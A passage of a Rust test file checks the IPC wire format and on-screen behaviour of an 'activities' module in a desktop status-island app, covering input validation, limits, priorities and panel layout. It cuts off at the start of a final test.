//! The activities module, tested through the simulator: the wire format of
//! `docs/LIVE-ACTIVITIES.md` command by command, then what the island shows for it.

use super::*;
use crate::app::{Env, WallClock};
use crate::config::Config;
use crate::ipc::{Request, Response};
use crate::modules::testing::with_cx;
use crate::modules::Nav;
use crate::sim::scenarios::HOSTILE;
use crate::sim::Sim;
use serde_json::{json, Value};
use std::path::{Path, PathBuf};

/// The line the document prints for a request that was taken.
const OK: &str = r#"{"ok":true,"data":null}"#;

/// The island with this module alone: nothing else to show, so idle is an empty pill.
fn island() -> Sim {
    Sim::new().with_modules(&[new])
}

/// Sends one line as it stands on the pipe and gives the line that comes back.
fn wire(sim: &mut Sim, line: &str) -> String {
    let request: Request = serde_json::from_str(line).expect("the request is JSON");
    serde_json::to_string(&sim.ipc(&request.target, &request.cmd, request.args)).unwrap()
}

/// The same for the `activities` target, with only the arguments written out.
fn call(sim: &mut Sim, cmd: &str, args: Value) -> String {
    serde_json::to_string(&sim.ipc("activities", cmd, args)).unwrap()
}

/// The line that comes back for a request that was refused.
fn refused(why: &str) -> String {
    serde_json::to_string(&Response::err(why)).unwrap()
}

fn listed(sim: &mut Sim) -> Value {
    sim.ipc("activities", "list", Value::Null).data["activities"].take()
}

/// What the island says about each of this module's activities, as (key, the rest).
fn shown(sim: &mut Sim) -> Vec<(String, Value)> {
    let all = sim.state()["activities"].take();
    all.as_array().into_iter().flatten().map(|a| (a["key"].as_str().unwrap_or_default().to_string(), a.clone())).collect()
}

// ---- the wire format of docs/LIVE-ACTIVITIES.md, command by command ----

#[test]
fn the_documents_own_exchange_goes_as_printed() {
    let mut sim = island();
    let start = r#"{"target":"activities","cmd":"start","args":{"id":"build","title":"Building","progress":0.4}}"#;
    assert_eq!(wire(&mut sim, start), r#"{"ok":true,"data":null}"#);
    let end = r#"{"target":"activities","cmd":"end","args":{"id":"bild"}}"#;
    assert_eq!(wire(&mut sim, end), r#"{"ok":false,"error":"no such activity: bild","data":null}"#);
}

#[test]
fn start_takes_what_the_command_line_sends() {
    let mut sim = island();
    // isle activity start backup "Backing up photos" --subtitle "Starting" --progress 0 --icon folder --color mint
    let backup = json!({ "id": "backup", "title": "Backing up photos", "subtitle": "Starting", "progress": 0.0, "icon": "folder", "color": "mint" });
    assert_eq!(call(&mut sim, "start", backup), OK);
    sim.run(0.2);
    // isle run -- cargo build --release
    assert_eq!(call(&mut sim, "start", json!({ "id": "run-4242", "title": "cargo build --release", "indeterminate": true })), OK);
    sim.run(0.2);
    // every optional field at once, a color by number, an id of the full 64 characters
    let long = "x".repeat(64);
    let all = json!({ "id": long, "title": "T", "subtitle": "S", "progress": 1, "icon": "image", "color": "#4CC2FF", "eta": 90.0, "priority": 255 });
    assert_eq!(call(&mut sim, "start", all), OK);
    sim.run(3.5);
    // list: the highest priority first, then the newer of two equals
    let expected = json!([
        { "id": long, "title": "T", "subtitle": "S", "progress": 1.0, "indeterminate": false, "elapsed": 3 },
        { "id": "run-4242", "title": "cargo build --release", "subtitle": null, "progress": null, "indeterminate": true, "elapsed": 3 },
        { "id": "backup", "title": "Backing up photos", "subtitle": "Starting", "progress": 0.0, "indeterminate": false, "elapsed": 3 },
    ]);
    assert_eq!(listed(&mut sim), expected);
    // the palette by name in any case, hex digits in either
    for color in ["amber", "mint", "sky", "coral", "violet", "Mint", "#4cc2ff", "#000000"] {
        assert_eq!(call(&mut sim, "start", json!({ "id": "c", "title": "Colors", "color": color })), OK, "{color}");
    }
    // an icon the island does not have is not an error
    assert_eq!(call(&mut sim, "start", json!({ "id": "i", "title": "Icons", "icon": "no-such-icon" })), OK);
    // nor is anything it was not asked about, or a null where nothing was meant
    assert_eq!(call(&mut sim, "start", json!({ "id": "n", "title": "Nulls", "subtitle": null, "progress": null, "color": null, "later": 1 })), OK);
    // a whole number may arrive as a float: some programs write every number that way
    assert_eq!(call(&mut sim, "start", json!({ "id": "f", "title": "Floats", "priority": 60.0 })), OK);
    assert_eq!(shown(&mut sim).iter().find(|(key, _)| key == "run:f").map(|(_, a)| &a["priority"]), Some(&json!(60)));
}

#[test]
fn start_says_what_is_missing_or_bad_and_then_starts_nothing() {
    let mut sim = island();
    let (long, wordy) = ("x".repeat(65), "w".repeat(100));
    for (args, why) in [
        (Value::Null, "missing id".to_string()),
        (json!({}), "missing id".into()),
        (json!({ "title": "No id" }), "missing id".into()),
        (json!({ "id": null, "title": "Nothing for an id" }), "missing id".into()),
        (json!({ "id": "", "title": "An empty id" }), "missing id".into()),
        (json!({ "id": " \t", "title": "An id of white space" }), "missing id".into()),
        (json!({ "id": 7, "title": "An id that is not text" }), "bad id: not text".into()),
        (json!({ "id": long, "title": "65 characters" }), "bad id: longer than 64 characters".into()),
        (json!({ "id": "a" }), "missing title".into()),
        (json!({ "id": "a", "title": "" }), "missing title".into()),
        (json!({ "id": "a", "title": " \t\n" }), "missing title".into()),
        // what is not text is not repeated: people's own words travel in these arguments
        (json!({ "id": "a", "title": 5 }), "bad title: not text".into()),
        (json!({ "id": "a", "title": { "text": "Tax return 2026" } }), "bad title: not text".into()),
        (json!({ "id": "a", "title": "T", "subtitle": 5 }), "bad subtitle: not text".into()),
        (json!({ "id": "a", "title": "T", "subtitle": ["D:\\Photos\\2026"] }), "bad subtitle: not text".into()),
        (json!({ "id": "a", "title": "T", "icon": ["x"] }), "bad icon: not text".into()),
        (json!({ "id": "a", "title": "T", "color": "reddish" }), "bad color: reddish".into()),
        (json!({ "id": "a", "title": "T", "color": "#12345" }), "bad color: #12345".into()),
        (json!({ "id": "a", "title": "T", "color": "4CC2FF" }), "bad color: 4CC2FF".into()),
        (json!({ "id": "a", "title": "T", "color": "#4CC2FF80" }), "bad color: #4CC2FF80".into()),
        (json!({ "id": "a", "title": "T", "color": "#ééé" }), "bad color: #ééé".into()),
        // six characters after the #, but not six hex digits
        (json!({ "id": "a", "title": "T", "color": "#+1+2+3" }), "bad color: #+1+2+3".into()),
        (json!({ "id": "a", "title": "T", "color": 7 }), "bad color: 7".into()),
        // a value that is named is named by its first 64 characters, text or not
        (json!({ "id": "a", "title": "T", "color": wordy }), format!("bad color: {}", "w".repeat(64))),
        (json!({ "id": "a", "title": "T", "color": "é".repeat(100) }), format!("bad color: {}", "é".repeat(64))),
        (json!({ "id": "a", "title": "T", "progress": [wordy] }), format!("bad progress: [\"{}", "w".repeat(62))),
        // a percentage where the fraction belongs is the likeliest mistake of all
        (json!({ "id": "a", "title": "T", "progress": 42 }), "bad progress: 42".into()),
        (json!({ "id": "a", "title": "T", "progress": -0.1 }), "bad progress: -0.1".into()),
        (json!({ "id": "a", "title": "T", "progress": "half" }), "bad progress: half".into()),
        (json!({ "id": "a", "title": "T", "indeterminate": "yes" }), "bad indeterminate: yes".into()),
        (json!({ "id": "a", "title": "T", "priority": 256 }), "bad priority: not a whole number from 0 to 255".into()),
        (json!({ "id": "a", "title": "T", "priority": -1 }), "bad priority: not a whole number from 0 to 255".into()),
        (json!({ "id": "a", "title": "T", "priority": 1.5 }), "bad priority: not a whole number from 0 to 255".into()),
        (json!({ "id": "a", "title": "T", "priority": "high" }), "bad priority: not a whole number from 0 to 255".into()),
        (json!({ "id": "a", "title": "T", "eta": -1 }), "bad eta: -1".into()),
        (json!({ "id": "a", "title": "T", "eta": "soon" }), "bad eta: soon".into()),
        (json!({ "id": "a", "title": "T", "eta": wordy }), format!("bad eta: {}", "w".repeat(64))),
    ] {
        assert_eq!(call(&mut sim, "start", args.clone()), refused(&why), "{args}");
        assert_eq!(listed(&mut sim), json!([]), "a refused start leaves nothing behind: {args}");
    }
    assert_eq!(sim.state()["owner"], Value::Null);
}

#[test]
fn starting_an_id_that_runs_updates_it() {
    let mut sim = island();
    assert_eq!(call(&mut sim, "start", json!({ "id": "a", "title": "First", "subtitle": "Kept", "progress": 0.2, "priority": 9 })), OK);
    sim.run(2.5);
    assert_eq!(call(&mut sim, "start", json!({ "id": "a", "title": "Second", "indeterminate": true })), OK);
    // one activity, its clock still running, with everything the second start did not name
    assert_eq!(listed(&mut sim), json!([{ "id": "a", "title": "Second", "subtitle": "Kept", "progress": null, "indeterminate": true, "elapsed": 2 }]));
    assert_eq!(shown(&mut sim)[0].1["priority"], 9);
    // the title is still required, and a bad value still changes nothing
    assert_eq!(call(&mut sim, "start", json!({ "id": "a" })), refused("missing title"));
    assert_eq!(call(&mut sim, "start", json!({ "id": "a", "title": "Third", "color": "nope" })), refused("bad color: nope"));
    assert_eq!(listed(&mut sim)[0]["title"], "Second");
}

#[test]
fn update_changes_what_it_names() {
    let mut sim = island();
    assert_eq!(call(&mut sim, "start", json!({ "id": "backup", "title": "Backing up photos", "subtitle": "Starting", "progress": 0.0 })), OK);
    // isle activity update backup --progress 42 --subtitle "D:\Photos\2026" --eta 90
    assert_eq!(call(&mut sim, "update", json!({ "id": "backup", "progress": 0.42, "subtitle": "D:\\Photos\\2026", "eta": 90.0 })), OK);
    let one = |sim: &mut Sim| listed(sim)[0].take();
    assert_eq!(one(&mut sim), json!({ "id": "backup", "title": "Backing up photos", "subtitle": "D:\\Photos\\2026", "progress": 0.42, "indeterminate": false, "elapsed": 0 }));
    // what `isle pipe` sends, four times a second
    assert_eq!(call(&mut sim, "update", json!({ "id": "backup", "progress": 0.4375 })), OK);
    assert_eq!(one(&mut sim)["progress"], 0.4375);
    // setting progress ends indeterminate, and the other way round
    assert_eq!(call(&mut sim, "update", json!({ "id": "backup", "indeterminate": true })), OK);
    assert_eq!((one(&mut sim)["progress"].take(), one(&mut sim)["indeterminate"].take()), (Value::Null, json!(true)));
    assert_eq!(call(&mut sim, "update", json!({ "id": "backup", "progress": 0.9 })), OK);
    assert_eq!((one(&mut sim)["progress"].take(), one(&mut sim)["indeterminate"].take()), (json!(0.9), json!(false)));
    // neither: it just runs, and shows how long it has been
    assert_eq!(call(&mut sim, "update", json!({ "id": "backup", "indeterminate": true })), OK);
    assert_eq!(call(&mut sim, "update", json!({ "id": "backup", "indeterminate": false })), OK);
    assert_eq!((one(&mut sim)["progress"].take(), one(&mut sim)["indeterminate"].take()), (Value::Null, json!(false)));
    // a request that names both: the fraction is the better answer
    assert_eq!(call(&mut sim, "update", json!({ "id": "backup", "indeterminate": true, "progress": 0.5 })), OK);
    assert_eq!((one(&mut sim)["progress"].take(), one(&mut sim)["indeterminate"].take()), (json!(0.5), json!(false)));
    // the title, every other field, and an empty subtitle to take it away
    let rest = json!({ "id": "backup", "title": "Still backing up", "subtitle": "", "icon": "folder", "color": "#FFB020", "priority": 70 });
    assert_eq!(call(&mut sim, "update", rest), OK);
    assert_eq!((one(&mut sim)["title"].take(), one(&mut sim)["subtitle"].take()), (json!("Still backing up"), Value::Null));
    assert_eq!(shown(&mut sim)[0].1["priority"], 70);
    // (a whole number that arrives as a float is the same number)
    assert_eq!(call(&mut sim, "update", json!({ "id": "backup", "priority": 71.0 })), OK);
    assert_eq!(shown(&mut sim)[0].1["priority"], 71);
    // an update with nothing but the id is fine and changes nothing
    assert_eq!(call(&mut sim, "update", json!({ "id": "backup" })), OK);
}

#[test]
fn update_says_what_is_wrong_and_then_changes_nothing() {
    let mut sim = island();
    assert_eq!(call(&mut sim, "update", json!({ "id": "nope", "progress": 0.5 })), refused("no such activity: nope"));
    // an id too long to exist is as unknown as any other: its first 64 characters come back
    let unknown = refused(&format!("no such activity: {}", "x".repeat(64)));
    assert_eq!(call(&mut sim, "update", json!({ "id": "x".repeat(65), "progress": 0.5 })), unknown);
    assert_eq!(call(&mut sim, "update", json!({ "progress": 0.5 })), refused("missing id"));
    assert_eq!(call(&mut sim, "update", json!({ "id": "  ", "progress": 0.5 })), refused("missing id"));
    assert_eq!(call(&mut sim, "update", json!({ "id": ["a"], "progress": 0.5 })), refused("bad id: not text"));
    assert_eq!(call(&mut sim, "update", Value::Null), refused("missing id"));
    assert_eq!(listed(&mut sim), json!([]), "an update starts nothing");
    assert_eq!(call(&mut sim, "start", json!({ "id": "a", "title": "Kept", "progress": 0.25 })), OK);
    let before = listed(&mut sim);
    for (args, why) in [
        (json!({ "id": "a", "title": "" }), "missing title"),
        (json!({ "id": "a", "title": "   " }), "missing title"),
        (json!({ "id": "a", "title": 5 }), "bad title: not text"),
        (json!({ "id": "a", "title": ["New"] }), "bad title: not text"),
        (json!({ "id": "a", "subtitle": { "folder": "D:\\Photos" } }), "bad subtitle: not text"),
        (json!({ "id": "a", "icon": 7 }), "bad icon: not text"),
        (json!({ "id": "a", "title": "New", "color": "nope" }), "bad color: nope"),
        (json!({ "id": "a", "subtitle": "New", "progress": 1.5 }), "bad progress: 1.5"),
        (json!({ "id": "a", "progress": 0.5, "priority": 900 }), "bad priority: not a whole number from 0 to 255"),
        (json!({ "id": "a", "progress": 0.5, "priority": 60.5 }), "bad priority: not a whole number from 0 to 255"),
        (json!({ "id": "a", "progress": 0.5, "eta": -1 }), "bad eta: -1"),
        (json!({ "id": "a", "progress": 0.5, "eta": "soon" }), "bad eta: soon"),
        (json!({ "id": "a", "progress": 0.5, "indeterminate": 1 }), "bad indeterminate: 1"),
    ] {
        assert_eq!(call(&mut sim, "update", args.clone()), refused(why), "{args}");
        assert_eq!(listed(&mut sim), before, "{args}");
    }
    // one that has ended is no longer there to update
    assert_eq!(call(&mut sim, "end", json!({ "id": "a" })), OK);
    assert_eq!(call(&mut sim, "update", json!({ "id": "a", "progress": 0.5 })), refused("no such activity: a"));
}

#[test]
fn end_takes_a_result_and_a_message() {
    let mut sim = island();
    let start = |sim: &mut Sim, id: &str| assert_eq!(call(sim, "start", json!({ "id": id, "title": "Backing up photos" })), OK);
    // isle activity end backup --message "1,204 photos saved"
    start(&mut sim, "backup");
    assert_eq!(call(&mut sim, "end", json!({ "id": "backup", "message": "1,204 photos saved" })), OK);
    assert_eq!(listed(&mut sim), json!([]), "what has ended is no longer listed");
    // isle activity end backup --fail --message "The drive is full"
    start(&mut sim, "backup");
    assert_eq!(call(&mut sim, "end", json!({ "id": "backup", "result": "fail", "message": "The drive is full" })), OK);
    // what `isle run` sends: a result always, a message only for a failure
    for end in [json!({ "result": "ok" }), json!({ "result": "fail", "message": "Exit code 3" }), json!({ "result": "cancel" })] {
        start(&mut sim, "run-1");
        let mut end = end;
        end["id"] = "run-1".into();
        assert_eq!(call(&mut sim, "end", end.clone()), OK, "{end}");
    }
    // and the least there is
    start(&mut sim, "bare");
    assert_eq!(call(&mut sim, "end", json!({ "id": "bare" })), OK);
}

#[test]
fn end_says_what_is_wrong_and_then_ends_nothing() {
    let mut sim = island();
    assert_eq!(call(&mut sim, "end", json!({ "id": "bild" })), refused("no such activity: bild"));
    // an id too long to exist is as unknown as any other: its first 64 characters come back
    let unknown = refused(&format!("no such activity: {}", "x".repeat(64)));
    assert_eq!(call(&mut sim, "end", json!({ "id": "x".repeat(65) })), unknown);
    assert_eq!(call(&mut sim, "end", json!({})), refused("missing id"));
    assert_eq!(call(&mut sim, "end", json!({ "id": "\n" })), refused("missing id"));
    assert_eq!(call(&mut sim, "end", json!({ "id": 7 })), refused("bad id: not text"));
    assert_eq!(call(&mut sim, "end", Value::Null), refused("missing id"));
    assert_eq!(call(&mut sim, "start", json!({ "id": "a", "title": "Running" })), OK);
    assert_eq!(call(&mut sim, "end", json!({ "id": "a", "result": "maybe" })), refused("bad result: maybe"));
    assert_eq!(call(&mut sim, "end", json!({ "id": "a", "result": true })), refused("bad result: true"));
    assert_eq!(call(&mut sim, "end", json!({ "id": "a", "result": "r".repeat(100) })), refused(&format!("bad result: {}", "r".repeat(64))));
    assert_eq!(call(&mut sim, "end", json!({ "id": "a", "message": 5 })), refused("bad message: not text"));
    assert_eq!(call(&mut sim, "end", json!({ "id": "a", "message": { "log": "C:\\Users\\me" } })), refused("bad message: not text"));
    assert_eq!(listed(&mut sim)[0]["id"], "a", "it still runs");
    // ended once, it is not there to end again
    assert_eq!(call(&mut sim, "end", json!({ "id": "a" })), OK);
    assert_eq!(call(&mut sim, "end", json!({ "id": "a" })), refused("no such activity: a"));
}

#[test]
fn notify_takes_a_title_and_what_goes_with_it() {
    let mut sim = island();
    // isle notify "Backup finished" "1,204 photos saved" --color mint --seconds 6
    let backup = json!({ "title": "Backup finished", "body": "1,204 photos saved", "color": "mint", "seconds": 6.0 });
    assert_eq!(call(&mut sim, "notify", backup), OK);
    // isle notify "Agent" "Waiting for your answer" --color amber
    assert_eq!(call(&mut sim, "notify", json!({ "title": "Agent", "body": "Waiting for your answer", "color": "amber" })), OK);
    assert_eq!(call(&mut sim, "notify", json!({ "title": "Only a title" })), OK);
    assert_eq!(call(&mut sim, "notify", json!({ "title": "With an icon", "icon": "coffee", "seconds": 0 })), OK);
    assert_eq!(call(&mut sim, "notify", json!({ "title": "With no such icon", "icon": "tea" })), OK);
    for (args, why) in [
        (Value::Null, "missing title"),
        (json!({}), "missing title"),
        (json!({ "title": "", "body": "A body alone" }), "missing title"),
        (json!({ "title": "  ", "body": "A body alone" }), "missing title"),
        (json!({ "title": 5 }), "bad title: not text"),
        (json!({ "title": "T", "color": "reddish" }), "bad color: reddish"),
        (json!({ "title": "T", "color": "#+1+2+3" }), "bad color: #+1+2+3"),
        (json!({ "title": "T", "seconds": -1 }), "bad seconds: -1"),
        (json!({ "title": "T", "seconds": "soon" }), "bad seconds: soon"),
        (json!({ "title": "T", "body": 5 }), "bad body: not text"),
        (json!({ "title": "T", "body": ["Dear Sam"] }), "bad body: not text"),
        (json!({ "title": "T", "icon": 5 }), "bad icon: not text"),
    ] {
        assert_eq!(call(&mut sim, "notify", args.clone()), refused(why), "{args}");
    }
    assert_eq!(listed(&mut sim), json!([]), "a message is not an activity");
}

#[test]
fn a_message_stays_for_a_minute_at_most() {
    let mut sim = island();
    // isle notify "Agent" "Waiting for your answer" --seconds 86400
    assert_eq!(call(&mut sim, "notify", json!({ "title": "Agent", "body": "Waiting for your answer", "seconds": 86400 })), OK);
    sim.advance(59.9);
    assert_eq!(sim.state()["presentation"], "banner", "more than 60 seconds are taken as 60");
    sim.advance(0.2);
    assert_eq!(sim.state()["owner"], Value::Null);
    // and exactly as long as it says up to there
    assert_eq!(call(&mut sim, "notify", json!({ "title": "Agent", "seconds": 60 })), OK);
    sim.advance(59.9);
    assert_eq!(sim.state()["presentation"], "banner");
}

#[test]
fn sixty_four_activities_run_at_once_and_no_more() {
    let mut sim = island();
    for i in 0..64 {
        assert_eq!(call(&mut sim, "start", json!({ "id": format!("job-{i}"), "title": "One of many" })), OK, "{i}");
    }
    assert_eq!(call(&mut sim, "start", json!({ "id": "one-more", "title": "One too many" })), refused("too many activities"));
    assert_eq!(listed(&mut sim).as_array().map(Vec::len), Some(64));
    // one that runs can still be started again (which updates it), and messages are not activities
    assert_eq!(call(&mut sim, "start", json!({ "id": "job-0", "title": "Started again" })), OK);
    assert_eq!(call(&mut sim, "notify", json!({ "title": "A message" })), OK);
    // an ending makes room at once, while it is still being announced
    assert_eq!(call(&mut sim, "end", json!({ "id": "job-1" })), OK);
    assert_eq!(call(&mut sim, "start", json!({ "id": "one-more", "title": "Room again" })), OK);
    assert_eq!(call(&mut sim, "start", json!({ "id": "another", "title": "One too many" })), refused("too many activities"));
}

/// An error text goes back over the pipe and into the log. Whatever a request holds, at
/// most 64 characters of it come back, and nothing of an argument that takes people's own text.
#[test]
fn no_answer_repeats_more_than_64_characters_of_a_request() {
    let mut sim = island();
    let private = "my own words ".repeat(40);
    let values = [json!(private), json!([private]), json!({ "said": private }), json!(-1.5), json!(true)];
    let names = ["id", "title", "subtitle", "icon", "color", "progress", "indeterminate", "eta", "priority", "result", "message", "body", "seconds", "buttons"];
    let mut refusals = 0;
    for cmd in ["start", "update", "end", "notify", "answer"] {
        for (name, value) in names.iter().flat_map(|name| values.iter().map(move |value| (*name, value))) {
            assert_eq!(call(&mut sim, "start", json!({ "id": "a", "title": "Running" })), OK);
            let mut args = json!({ "id": "a", "title": "T" });
            args[name] = value.clone();
            let Some(said) = sim.ipc("activities", cmd, args).error else { continue };
            refusals += 1;
            assert!(said.chars().count() <= "bad indeterminate: ".len() + 64, "{cmd}, {name}: {said}");
            if ["title", "subtitle", "icon", "message", "body", "buttons"].contains(&name) {
                assert!(!said.contains("my own"), "{cmd}, {name}: {said}");
            }
        }
    }
    assert!(refusals > 100, "{refusals} requests were refused");
}

#[test]
fn list_and_clear_need_no_arguments() {
    let mut sim = island();
    let empty = r#"{"ok":true,"data":{"activities":[]}}"#;
    assert_eq!(wire(&mut sim, r#"{"target":"activities","cmd":"list"}"#), empty, "as `isle activity list` sends it");
    assert_eq!(call(&mut sim, "start", json!({ "id": "build", "title": "Building", "progress": 0.4 })), OK);
    assert_eq!(call(&mut sim, "start", json!({ "id": "old", "title": "Ended" })), OK);
    assert_eq!(call(&mut sim, "end", json!({ "id": "old" })), OK);
    assert_eq!(call(&mut sim, "notify", json!({ "title": "A message", "seconds": 60 })), OK);
    sim.run(3.5);
    let one = json!({ "activities": [{ "id": "build", "title": "Building", "subtitle": null, "progress": 0.4, "indeterminate": false, "elapsed": 3 }] });
    assert_eq!(sim.ipc("activities", "list", json!({})).data, one);
    assert_eq!(shown(&mut sim).len(), 2, "the activity and the banner of the one that ended; the message waits for its turn");
    // clear is the way out for everything: what runs, what is being announced, messages
    assert_eq!(wire(&mut sim, r#"{"target":"activities","cmd":"clear"}"#), OK);
    assert_eq!(wire(&mut sim, r#"{"target":"activities","cmd":"list","args":null}"#), empty);
    assert_eq!(shown(&mut sim).len(), 0);
    assert_eq!(call(&mut sim, "clear", json!({})), OK, "with nothing to clear too");
    // what the module does not know is the island's to refuse
    assert_eq!(call(&mut sim, "dance", Value::Null), refused("unknown command activities.dance"));
}

// ---- on the island ----

#[test]
fn an_activity_takes_the_pill_lights_the_edge_and_says_how_it_ended() {
    let mut sim = island();
    assert_eq!(call(&mut sim, "start", json!({ "id": "build", "title": "Building", "indeterminate": true })), OK);
    let state = sim.state();
    assert_eq!((&state["presentation"], &state["owner"]), (&json!("compact"), &json!({ "module": "activities", "key": "run:build" })));
    let a = &state["activities"][0];
    assert_eq!((&a["kind"], &a["priority"], &a["busy"], &a["progress"], &a["expandable"]), (&json!("live"), &json!(50), &json!(true), &Value::Null, &json!(true)));
    sim.run(1.5);
    // no telling how far: the segment travels the edge, a step every sixtieth of a second on a wake of the island's
    let update = sim.update();
    assert!(update.redraw && update.next_wake.is_some_and(|wake| (wake - 1.0 / 60.0).abs() < 0.001), "{update:?}");

    // a fraction: the edge shows it, and once it has moved there the island sleeps
    assert_eq!(call(&mut sim, "update", json!({ "id": "build", "progress": 0.5 })), OK);
    let a = shown(&mut sim).remove(0).1;
    assert_eq!((&a["busy"], &a["progress"]), (&json!(false), &json!(0.5)));
    sim.run(2.0);
    assert!(!sim.update().animating && sim.update().next_wake.is_none(), "{:?}", sim.update());

    // the end: a banner with the whole edge lit, for four seconds
    assert_eq!(call(&mut sim, "end", json!({ "id": "build" })), OK);
    let state = sim.state();
    assert_eq!(state["presentation"], "banner");
    assert_eq!(state["owner"]["module"], "activities");
    let a = &state["activities"][0];
    assert_eq!((&a["kind"], &a["form"], &a["progress"], &a["role"]), (&json!("transient"), &json!("banner"), &json!(1.0), &json!("pill")));
    sim.run(3.9);
    assert_eq!(sim.state()["presentation"], "banner");
    sim.run(0.2);
    assert_eq!(sim.state()["owner"], Value::Null, "then the pill is handed back");
    sim.run(1.0);
    assert!(!sim.update().animating && sim.update().next_wake.is_none(), "and nothing is left to wait for: {:?}", sim.update());
}

#[test]
fn the_highest_priority_is_shown_first() {
    let mut sim = island();
    for (id, priority) in [("low", json!(10)), ("usual", Value::Null), ("high", json!(200))] {
        assert_eq!(call(&mut sim, "start", json!({ "id": id, "title": id, "priority": priority })), OK);
        sim.run(0.2);
    }
    let ids = |sim: &mut Sim| listed(sim).as_array().unwrap().iter().map(|a| a["id"].as_str().unwrap().to_string()).collect::<Vec<_>>();
    let (state, order) = (sim.state(), ids(&mut sim));
    assert_eq!((&state["owner"]["key"], &state["bubble"]["key"]), (&json!("run:high"), &json!("run:usual")));
    assert_eq!(order, ["high", "usual", "low"]);
    // an update can change the order, and of two equals the newer is first
    assert_eq!(call(&mut sim, "update", json!({ "id": "low", "priority": 255 })), OK);
    assert_eq!(call(&mut sim, "start", json!({ "id": "newer", "title": "Newer", "priority": 200 })), OK);
    let (state, order) = (sim.state(), ids(&mut sim));
    assert_eq!((&state["owner"]["key"], &state["bubble"]["key"]), (&json!("run:low"), &json!("run:newer")));
    assert_eq!(order, ["low", "newer", "high", "usual"]);
}

/// The main glass, in pixels on the monitor (which are logical pixels on this display).
fn glass(sim: &mut Sim) -> Rect {
    let state = sim.state();
    let of = |side: &str| state["glass"][side].as_f64().unwrap_or(f64::NAN) as f32;
    Rect { x: of("x"), y: of("y"), w: of("w"), h: of("h") }
}

fn ids(sim: &mut Sim) -> Vec<String> {
    listed(sim).as_array().into_iter().flatten().map(|a| a["id"].as_str().unwrap_or_default().to_string()).collect()
}

#[test]
fn the_pill_counts_the_seconds_only_while_it_shows_them() {
    let mut sim = island();
    // neither a fraction nor "no telling": it just runs, and the pill says for how long
    assert_eq!(call(&mut sim, "start", json!({ "id": "a", "title": "Waiting for review" })), OK);
    let a = shown(&mut sim).remove(0).1;
    assert_eq!((&a["busy"], &a["progress"]), (&json!(false), &Value::Null));
    sim.run(2.25);
    let update = sim.update();
    assert!(!update.animating, "between two seconds the island sleeps");
    assert!(update.next_wake.is_some_and(|wake| (wake - 0.75).abs() < 0.02), "until the next one: {update:?}");
    let narrow = glass(&mut sim).w;
    // ten minutes take a digit more, and the pill makes room once
    sim.advance(600.0);
    sim.run(1.0);
    assert!(glass(&mut sim).w > narrow + 5.0, "{narrow} then {}", glass(&mut sim).w);
    // with a percentage there is nothing to count, and the pill keeps its width from 0 to 100%
    assert_eq!(call(&mut sim, "update", json!({ "id": "a", "progress": 0.0 })), OK);
    sim.run(1.0);
    let width = glass(&mut sim).w;
    for fraction in [0.07, 0.5, 1.0] {
        assert_eq!(call(&mut sim, "update", json!({ "id": "a", "progress": fraction })), OK);
        sim.run(1.0);
        assert_eq!(glass(&mut sim).w, width, "at {fraction}");
    }
    assert!(!sim.update().animating && sim.update().next_wake.is_none(), "{:?}", sim.update());
}

#[test]
fn the_view_lists_them_and_its_dismiss_button_is_the_way_out() {
    let mut sim = island();
    for id in ["older", "newer"] {
        assert_eq!(call(&mut sim, "start", json!({ "id": id, "title": id })), OK);
        sim.run(0.2);
    }
    sim.click_pill();
    sim.run(1.5);
    let state = sim.state();
    assert_eq!((&state["view"], &state["presentation"], &state["focus"]), (&json!("activities"), &json!("expanded"), &json!("held")));
    let panel = glass(&mut sim);
    assert_eq!((panel.w, panel.h), (380.0, 2.0 * 20.0 + 2.0 * (HEAD + LINE) + BLOCK_GAP), "two blocks of a title and a time");
    // the newer is on top, and its dismiss button at the right of its first line
    sim.click(panel.right() - 25.0, panel.y + 20.0 + HEAD / 2.0);
    sim.run(1.5);
    assert_eq!(ids(&mut sim), ["older"]);
    assert_eq!(sim.state()["view"], "activities", "one is left: the view stays");
    // the script that posted it finds out with its next update
    assert_eq!(call(&mut sim, "update", json!({ "id": "newer", "progress": 0.5 })), refused("no such activity: newer"));
    // one block in the smallest panel there is: it sits in the middle
    let panel = glass(&mut sim);
    assert_eq!(panel.h, 120.0);
    sim.click(panel.right() - 25.0, panel.y + (panel.h - LINE) / 2.0);
    sim.run(1.5);
    assert_eq!(ids(&mut sim), Vec::<String>::new());
    let state = sim.state();
    assert_eq!((&state["view"], &state["owner"]), (&Value::Null, &Value::Null), "nothing is left: the view has closed");
    assert!(!sim.update().animating);
}

#[test]
fn an_ending_shows_in_the_open_view_and_the_view_closes_after_the_last() {
    let mut sim = island();
    assert_eq!(call(&mut sim, "start", json!({ "id": "a", "title": "Building", "indeterminate": true })), OK);
    sim.click_pill();
    sim.run(0.8);
    assert_eq!(sim.state()["view"], "activities");
    assert_eq!(call(&mut sim, "end", json!({ "id": "a", "result": "fail", "message": "Exit code 1" })), OK);
    sim.run(3.9);
    let state = sim.state();
    assert_eq!((&state["view"], &state["presentation"]), (&json!("activities"), &json!("expanded")), "it says so in place");
    sim.run(0.3);
    let state = sim.state();
    assert_eq!((&state["view"], &state["owner"]), (&Value::Null, &Value::Null), "and four seconds on the view closes by itself");
}

#[test]
fn in_the_view_a_title_has_no_less_room_than_in_the_pill() {
    let mut sim = island();
    assert_eq!(call(&mut sim, "start", json!({ "id": "a", "title": "Backing up photos", "progress": 0.42 })), OK);
    sim.run(0.5);
    sim.click_pill();
    sim.run(1.5);
    let panel = glass(&mut sim);
    assert_eq!(panel.w, 380.0);
    // next to the widest percentage there is, and the dismiss button: the 220 the pill gives a title, or more
    let widest = Gfx::new().measure("100%", &THEME.secondary(THEME.body)).w;
    let title = panel.w - 2.0 * THEME.pad_panel - COLUMN - HEAD - (widest + 10.0) - 6.0;
    assert!(title >= 220.0, "{title} for a title, {widest} for the percentage");
}

/// The platform's loop on a display of 165 Hz, for a second: a turn with every refresh after
/// a picture was drawn, asleep until `next_wake` otherwise (as the core's own test of the
/// pill's edge plays it). Gives the number of pictures drawn.
fn pictures_in_a_second(sim: &mut Sim) -> u32 {
    let (mut passed, mut pictures) = (0.0, 0);
    while passed < 1.0 {
        let update = sim.update();
        assert!(!update.animating, "work of unknown length can take hours: nothing of it is motion at the display's rate: {update:?}");
        // (a timer is no finer than a millisecond)
        let step = if update.redraw { 1.0 / 165.0 } else { update.next_wake.expect("a wake for the segment's next step").max(0.001) };
        sim.advance(step);
        passed += step;
        pictures += sim.update().redraw as u32;
    }
    pictures
}

#[test]
fn a_segment_that_travels_moves_sixty_times_a_second_and_not_with_every_frame() {
    // round the bubble: one with a percentage has the pill (nothing of it moves), one with no telling how far the bubble
    let mut sim = island();
